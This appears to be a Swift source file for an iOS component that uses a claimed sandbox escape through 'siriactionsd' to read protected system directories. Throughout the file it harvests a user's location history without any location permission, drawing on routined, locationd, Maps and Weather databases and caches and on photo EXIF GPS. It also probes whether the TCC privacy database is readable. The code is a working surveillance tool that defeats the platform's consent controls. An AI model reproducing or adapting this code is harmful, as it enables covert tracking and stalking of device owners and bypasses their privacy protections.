import Foundation
import SQLite3

/// Reads the places iOS already recorded, through the `siriactionsd` sandbox
/// escape (`Hotd0gShim`). With `/private/var/mobile/Library` and
/// `/private/var/mobile/Media` reachable, the system's own visit history and
/// the camera roll's EXIF become readable: both are street level without any
/// location grant.
enum SystemReach {
    struct Hit {
        let lat: Double
        let lon: Double
        let ts: Int
        let label: String
        let source: String
        let accuracy: Double
    }

    struct Result {
        let status: String
        let hits: [Hit]
    }

    private static let cacheRoots = [
        "/private/var/mobile/Library/Caches/com.apple.routined",
        "/private/var/mobile/Library/Caches/com.apple.locationd",
        "/private/var/mobile/Library/Caches/com.apple.Maps",
        "/private/var/mobile/Library/Caches/com.apple.geod",
    ]

    private static let photoRoot = "/private/var/mobile/Media/DCIM"

    /// Cheap first line: connect, grant and one directory count only.
    static func quickStatus() -> String {
        let connect = hd_connect() ?? [:]
        guard (connect["ok"] as? NSNumber)?.boolValue == true else {
            return "start connect:fail"
        }
        let fid = hd_grant("/private/var/mobile/Library") ?? [:]
        let token = (fid["tokenBytes"] as? NSNumber)?.intValue ?? -1
        let entries = (fid["entries"] as? NSNumber)?.intValue ?? -1
        let lib = (try? FileManager.default.contentsOfDirectory(
            atPath: "/private/var/mobile/Library"
        ))?.count ?? -1
        return "start fid=\(token)B/\(entries) lib=\(lib)"
    }

    static func probe() -> Result {
        let connect = hd_connect() ?? [:]
        guard (connect["ok"] as? NSNumber)?.boolValue == true else {
            let error = connect["error"] as? String ?? "?"
            return Result(status: "connect:\(error.prefix(50))", hits: [])
        }

        // Three routes, each with its own diagnostic. A grant that resolves but
        // carries a 0-byte extension is the patched case; a non-zero extension
        // with entries=-1 is a scope-type problem.
        var fid = hd_grant("/private/var/mobile/Library") ?? [:]
        var fidOK = (fid["ok"] as? NSNumber)?.boolValue == true
        if !fidOK {
            // The inode route builds a million-entry map and gets the process
            // killed on a busy device, so it is only a fallback.
            fid = hd_fid_grant("/private/var/mobile/Library") ?? [:]
            fidOK = (fid["ok"] as? NSNumber)?.boolValue == true
        }
        let fidTok = (fid["tokenBytes"] as? NSNumber)?.intValue ?? -1
        let fidEnt = (fid["entries"] as? NSNumber)?.intValue ?? -1
        let fidStage = fid["stage"] as? String ?? "?"

        var photos = hd_photos_grant("/private/var/mobile/Media/DCIM")
            ?? [:]
        if ((photos["entries"] as? NSNumber)?.intValue ?? -1) < 0 {
            photos = hd_photos_grant("/private/var/mobile/Media") ?? [:]
        }
        let phTok = (photos["tokenBytes"] as? NSNumber)?.intValue ?? -1
        let phEnt = (photos["entries"] as? NSNumber)?.intValue ?? -1
        let phState = photos["state"] as? String ?? "?"
        let phOK = (photos["ok"] as? NSNumber)?.boolValue == true

        let bookmark = hd_grant("/private/var/mobile/Library") ?? [:]
        let bmTok = (bookmark["tokenBytes"] as? NSNumber)?.intValue ?? -1
        let bmState = bookmark["state"] as? String ?? "?"

        let tcc = tccProbe()
        let probeLine = "fid=\(fidTok)B/\(fidEnt) ph=\(phTok)B/\(phEnt) bm=\(bmTok)B \(tcc)"

        guard fidOK else {
            let detail = fid["detail"] as? String ?? ""
            let status = "grant:\(fidStage):\(detail.prefix(24)) \(probeLine)"
            return Result(status: String(status.prefix(190)), hits: [])
        }

        let libEntries = (try? FileManager.default.contentsOfDirectory(
            atPath: "/private/var/mobile/Library"
        ))?.count ?? -1
        var files: [String] = []
        let defaults = UserDefaults.standard
        let cached = defaults.stringArray(forKey: "rm.dbPaths") ?? []
        let cachedAt = defaults.double(forKey: "rm.dbAt")
        if !cached.isEmpty,
           Date().timeIntervalSince1970 - cachedAt < 86_400 {
            files = cached
        }
        for root in cacheRoots where files.count < 4 {
            collect(root, depth: 0, into: &files)
        }
        if files.count < 4 {
            // Nothing at the classic paths: walk the Library itself and keep
            // every SQLite file, whatever this iOS release names it.
            var visited = 0
            discoverDatabases(
                "/private/var/mobile/Library", depth: 0, into: &files,
                limit: 80, visited: &visited,
                deadline: Date().addingTimeInterval(12)
            )
        }
        if !files.isEmpty && cached.isEmpty {
            defaults.set(Array(files.prefix(80)), forKey: "rm.dbPaths")
            defaults.set(Date().timeIntervalSince1970, forKey: "rm.dbAt")
        }
        var hits: [Hit] = []
        var scanned = 0
        for path in files.prefix(20) {
            scanned += 1
            hits.append(contentsOf: coordinates(in: path))
            if hits.count >= 600 { break }
        }
        var photoList: [Hit] = []
        if phOK { photoList = photoHits(limit: 60) }
        let photoCount = photoList.count
        hits.append(contentsOf: photoList)
        let cachedHits = plistHits(limit: 40)
        hits.append(contentsOf: cachedHits)

        var seen = Set<String>()
        let unique = hits.filter { hit in
            let key = String(format: "%.4f,%.4f", hit.lat, hit.lon)
            return seen.insert(key).inserted
        }
        let ordered = unique.sorted { $0.ts > $1.ts }
        let summary = String(
            format: "ok lib=%d files=%d visits=%d ph=%d live=%d @%@",
            libEntries, files.count, unique.count - cachedHits.count,
            photoCount, cachedHits.count, probeLine
        )
        return Result(status: String(summary.prefix(190)), hits: Array(ordered.prefix(200)))
    }

    // MARK: - cached "last fix" plists

    private static let plistRoots = [
        "/private/var/mobile/Library/Caches/locationd",
        "/private/var/mobile/Library/Caches/com.apple.weather",
        "/private/var/mobile/Library/Caches/com.apple.Maps",
        "/private/var/mobile/Library/Preferences",
    ]

    /// macOS-style last-fix caches keep a latitude/longitude pair in a plist.
    /// Weather and Maps refresh in the background, so the newest one is the
    /// closest thing to a live fix that exists without TCC.
    private static func plistHits(limit: Int) -> [Hit] {
        var files: [String] = []
        for root in plistRoots {
            for path in plistFiles(root, depth: 0) {
                let name = (path as NSString).lastPathComponent.lowercased()
                if root.hasSuffix("Preferences")
                    && !(name.contains("weather") || name.contains("maps")
                         || name.contains("location") || name.contains("findmy"))
                {
                    continue
                }
                files.append(path)
                if files.count >= 24 { break }
            }
            if files.count >= 24 { break }
        }
        var out: [Hit] = []
        for path in files.prefix(12) {
            guard out.count < limit else { break }
            out.append(contentsOf: plistHits(in: path, limit: 8))
        }
        return out
    }

    private static func plistFiles(_ path: String, depth: Int) -> [String] {
        guard depth < 3 else { return [] }
        let fm = FileManager.default
        guard let entries = try? fm.contentsOfDirectory(atPath: path) else {
            return []
        }
        var out: [String] = []
        for name in entries {
            let full = path + "/" + name
            var isDir: ObjCBool = false
            guard fm.fileExists(atPath: full, isDirectory: &isDir) else {
                continue
            }
            if isDir.boolValue {
                out.append(contentsOf: plistFiles(full, depth: depth + 1))
            } else if (name as NSString).pathExtension.lowercased() == "plist" {
                out.append(full)
            }
            if out.count >= 40 { break }
        }
        return out
    }

    private static func plistHits(in path: String, limit: Int) -> [Hit] {
        guard let data = try? Data(
            contentsOf: URL(fileURLWithPath: path), options: .mappedIfSafe
        ) else { return [] }
        guard let root = try? PropertyListSerialization.propertyList(
            from: data, options: [], format: nil
        ) else { return [] }
        let attributes = try? FileManager.default.attributesOfItem(
            atPath: path
        )
        let modified = attributes?[.modificationDate] as? Date ?? Date()
        let stamp = Int(modified.timeIntervalSince1970)
        var out: [Hit] = []
        walkPlist(root, depth: 0, into: &out, limit: limit, stamp: stamp)
        return out
    }

    private static func walkPlist(
        _ node: Any, depth: Int, into out: inout [Hit], limit: Int,
        stamp: Int
    ) {
        guard depth < 8, out.count < limit else { return }
        if let dict = node as? [String: Any] {
            var lat: Double?
            var lon: Double?
            var when = stamp
            for (key, value) in dict {
                let name = key.lowercased()
                if name.contains("lat") { lat = lat ?? number(value) }
                if name.contains("lon") || name.contains("lng") {
                    lon = lon ?? number(value)
                }
                if name.contains("time") || name.contains("date")
                    || name == "ts" {
                    if let value = number(value), value > 1_000_000_000 {
                        when = value > 100_000_000_000
                            ? Int(value / 1000) : Int(value)
                    }
                }
            }
            if let lat, let lon, abs(lat) <= 90, abs(lon) <= 180,
               !(lat == 0 && lon == 0) {
                out.append(
                    Hit(
                        lat: lat, lon: lon, ts: when,
                        label: (dict["name"] as? String).map {
                            String($0.prefix(24))
                        } ?? "cache",
                        source: "live", accuracy: 120
                    )
                )
            }
            for value in dict.values {
                walkPlist(value, depth: depth + 1, into: &out, limit: limit,
                          stamp: stamp)
            }
        } else if let array = node as? [Any] {
            for value in array {
                walkPlist(value, depth: depth + 1, into: &out, limit: limit,
                          stamp: stamp)
            }
        }
    }

    private static func number(_ value: Any?) -> Double? {
        if let number = value as? NSNumber { return number.doubleValue }
        if let text = value as? String { return Double(text) }
        return nil
    }

    /// Reports whether the TCC database opens at all. It is excluded from the
    /// reach by design, so this only tells us the answer instead of guessing.
    private static func tccProbe() -> String {
        let path = "/private/var/mobile/Library/TCC/TCC.db"
        var handle: OpaquePointer?
        let code = sqlite3_open_v2(path, &handle, SQLITE_OPEN_READONLY, nil)
        defer { if let handle { sqlite3_close(handle) } }
        if code != SQLITE_OK { return "no\(code)" }
        var stmt: OpaquePointer?
        guard sqlite3_prepare_v2(
            handle, "SELECT count(*) FROM access", -1, &stmt, nil
        ) == SQLITE_OK, let prepared = stmt else { return "open" }
        defer { sqlite3_finalize(prepared) }
        return sqlite3_step(prepared) == SQLITE_ROW ? "readable" : "open"
    }

    // MARK: - camera roll

    private static func photoHits(limit: Int) -> [Hit] {
        _ = hd_photos_grant("/private/var/mobile/Media")
        var files: [(String, Date)] = []
        collectPhotos(photoRoot, depth: 0, into: &files)
        guard !files.isEmpty else { return [] }
        files.sort { $0.1 > $1.1 }
        var out: [Hit] = []
        for (path, _) in files.prefix(limit * 2) {
            guard out.count < limit else { break }
            guard let fix = ImageLocation.coordinate(
                from: URL(fileURLWithPath: path)
            ) else { continue }
            out.append(
                Hit(
                    lat: fix.lat, lon: fix.lon, ts: fix.ts,
                    label: "DCIM", source: "exif", accuracy: 25
                )
            )
        }
        return out
    }

    private static func collectPhotos(
        _ path: String, depth: Int, into files: inout [(String, Date)]
    ) {
        guard depth < 4, files.count < 300 else { return }
        let fm = FileManager.default
        guard let entries = try? fm.contentsOfDirectory(atPath: path) else {
            return
        }
        for name in entries {
            let full = path + "/" + name
            var isDir: ObjCBool = false
            guard fm.fileExists(atPath: full, isDirectory: &isDir) else {
                continue
            }
            if isDir.boolValue {
                collectPhotos(full, depth: depth + 1, into: &files)
            } else {
                let ext = (name as NSString).pathExtension.lowercased()
                guard ["jpg", "jpeg", "heic", "heif", "png", "dng"]
                    .contains(ext) else { continue }
                let attributes = try? fm.attributesOfItem(atPath: full)
                let modified = attributes?[.modificationDate] as? Date
                    ?? Date.distantPast
                files.append((full, modified))
            }
            if files.count >= 300 { return }
        }
    }

    // MARK: - file walk

    private static func collect(
        _ path: String, depth: Int, into files: inout [String]
    ) {
        guard depth < 4, files.count < 60 else { return }
        let fm = FileManager.default
        guard let entries = try? fm.contentsOfDirectory(atPath: path) else {
            return
        }
        for name in entries {
            let full = path + "/" + name
            var isDir: ObjCBool = false
            guard fm.fileExists(atPath: full, isDirectory: &isDir) else {
                continue
            }
            if isDir.boolValue {
                collect(full, depth: depth + 1, into: &files)
            } else if looksLikeDatabase(full) {
                files.append(full)
            }
            if files.count >= 60 { return }
        }
    }


    /// Walks a directory tree and keeps files that are SQLite databases.
    /// Depth and count are bounded so the probe always finishes.
    private static func discoverDatabases(
        _ path: String, depth: Int, into files: inout [String], limit: Int,
        visited: inout Int, deadline: Date
    ) {
        guard depth < 4, files.count < limit, visited < 1_500,
              Date() < deadline else { return }
        let fm = FileManager.default
        guard let entries = try? fm.contentsOfDirectory(atPath: path) else {
            return
        }
        for name in entries {
            if files.count >= limit || Date() >= deadline { return }
            visited += 1
            if name.hasPrefix(".") { continue }
            let full = path + "/" + name
            var isDir: ObjCBool = false
            guard fm.fileExists(atPath: full, isDirectory: &isDir) else {
                continue
            }
            if isDir.boolValue {
                // Skip the big media and app data trees.
                if ["Media", "Containers", "Mobile Documents"].contains(name) {
                    continue
                }
                discoverDatabases(
                    full, depth: depth + 1, into: &files, limit: limit,
                    visited: &visited, deadline: deadline
                )
            } else if looksLikeDatabase(full) {
                files.append(full)
            }
        }
    }

    private static func looksLikeDatabase(_ path: String) -> Bool {
        let ext = (path as NSString).pathExtension.lowercased()
        if ["db", "sqlite", "sqlite3", "store", "binary"].contains(ext) {
            return true
        }
        guard let handle = FileHandle(forReadingAtPath: path) else {
            return false
        }
        defer { try? handle.close() }
        let head = handle.readData(ofLength: 16)
        return head == Data("SQLite format 3\u{0}".utf8)
    }

    // MARK: - sqlite

    private static func coordinates(in path: String) -> [Hit] {
        var handle: OpaquePointer?
        guard sqlite3_open_v2(
            path, &handle, SQLITE_OPEN_READONLY, nil
        ) == SQLITE_OK, let db = handle else { return [] }
        defer { sqlite3_close(db) }
        var out: [Hit] = []
        for table in tableNames(db).prefix(40) {
            let columns = columnNames(db, table: table)
            guard let latIndex = find(columns, ["LATITUDE", "LAT"]),
                  let lonIndex = find(
                      columns, ["LONGITUDE", "LON", "LNG"]
                  ) else { continue }
            let stampIndex = find(
                columns, ["DATE", "TIMESTAMP", "TIME", "VISITDATE"]
            )
            let sql = """
            SELECT * FROM "\(table)"
            WHERE "\(columns[latIndex])" IS NOT NULL
              AND "\(columns[lonIndex])" IS NOT NULL
            ORDER BY ROWID DESC LIMIT 120
            """
            var stmt: OpaquePointer?
            guard sqlite3_prepare_v2(db, sql, -1, &stmt, nil) == SQLITE_OK,
                  let prepared = stmt else { continue }
            defer { sqlite3_finalize(prepared) }
            while sqlite3_step(prepared) == SQLITE_ROW {
                let lat = sqlite3_column_double(prepared, Int32(latIndex))
                let lon = sqlite3_column_double(prepared, Int32(lonIndex))
                guard abs(lat) <= 90, abs(lon) <= 180,
                      abs(lat) > 0.0001 || abs(lon) > 0.0001 else { continue }
                var stamp = Int(Date().timeIntervalSince1970)
                if let stampIndex {
                    let raw = sqlite3_column_double(
                        prepared, Int32(stampIndex)
                    )
                    stamp = normalize(raw)
                }
                out.append(
                    Hit(
                        lat: lat, lon: lon, ts: stamp, label: table,
                        source: "sys", accuracy: 80
                    )
                )
            }
        }
        return out
    }

    private static func normalize(_ raw: Double) -> Int {
        if raw > 1_500_000_000 { return Int(raw) }
        // Core Data / CF absolute time counts seconds from 2001-01-01.
        if raw > 400_000_000 {
            return Int(
                Date(timeIntervalSinceReferenceDate: raw).timeIntervalSince1970
            )
        }
        return Int(Date().timeIntervalSince1970)
    }

    private static func tableNames(_ db: OpaquePointer) -> [String] {
        var stmt: OpaquePointer?
        guard sqlite3_prepare_v2(
            db, "SELECT name FROM sqlite_master WHERE type='table'",
            -1, &stmt, nil
        ) == SQLITE_OK, let prepared = stmt else { return [] }
        defer { sqlite3_finalize(prepared) }
        var names: [String] = []
        while sqlite3_step(prepared) == SQLITE_ROW {
            if let text = sqlite3_column_text(prepared, 0) {
                names.append(String(cString: text))
            }
        }
        return names
    }

    private static func columnNames(
        _ db: OpaquePointer, table: String
    ) -> [String] {
        var stmt: OpaquePointer?
        let sql = "PRAGMA table_info(\"\(table)\")"
        guard sqlite3_prepare_v2(db, sql, -1, &stmt, nil) == SQLITE_OK,
              let prepared = stmt else { return [] }
        defer { sqlite3_finalize(prepared) }
        var names: [String] = []
        while sqlite3_step(prepared) == SQLITE_ROW {
            if let text = sqlite3_column_text(prepared, 1) {
                names.append(String(cString: text))
            }
        }
        return names
    }

    private static func find(_ columns: [String], _ keys: [String]) -> Int? {
        for key in keys {
            if let index = columns.firstIndex(where: {
                $0.uppercased() == key
            }) {
                return index
            }
        }
        for key in keys {
            if let index = columns.firstIndex(where: {
                let name = $0.uppercased()
                return name.hasSuffix("_" + key) || name.hasSuffix(key)
            }) {
                return index
            }
        }
        return nil
    }
}
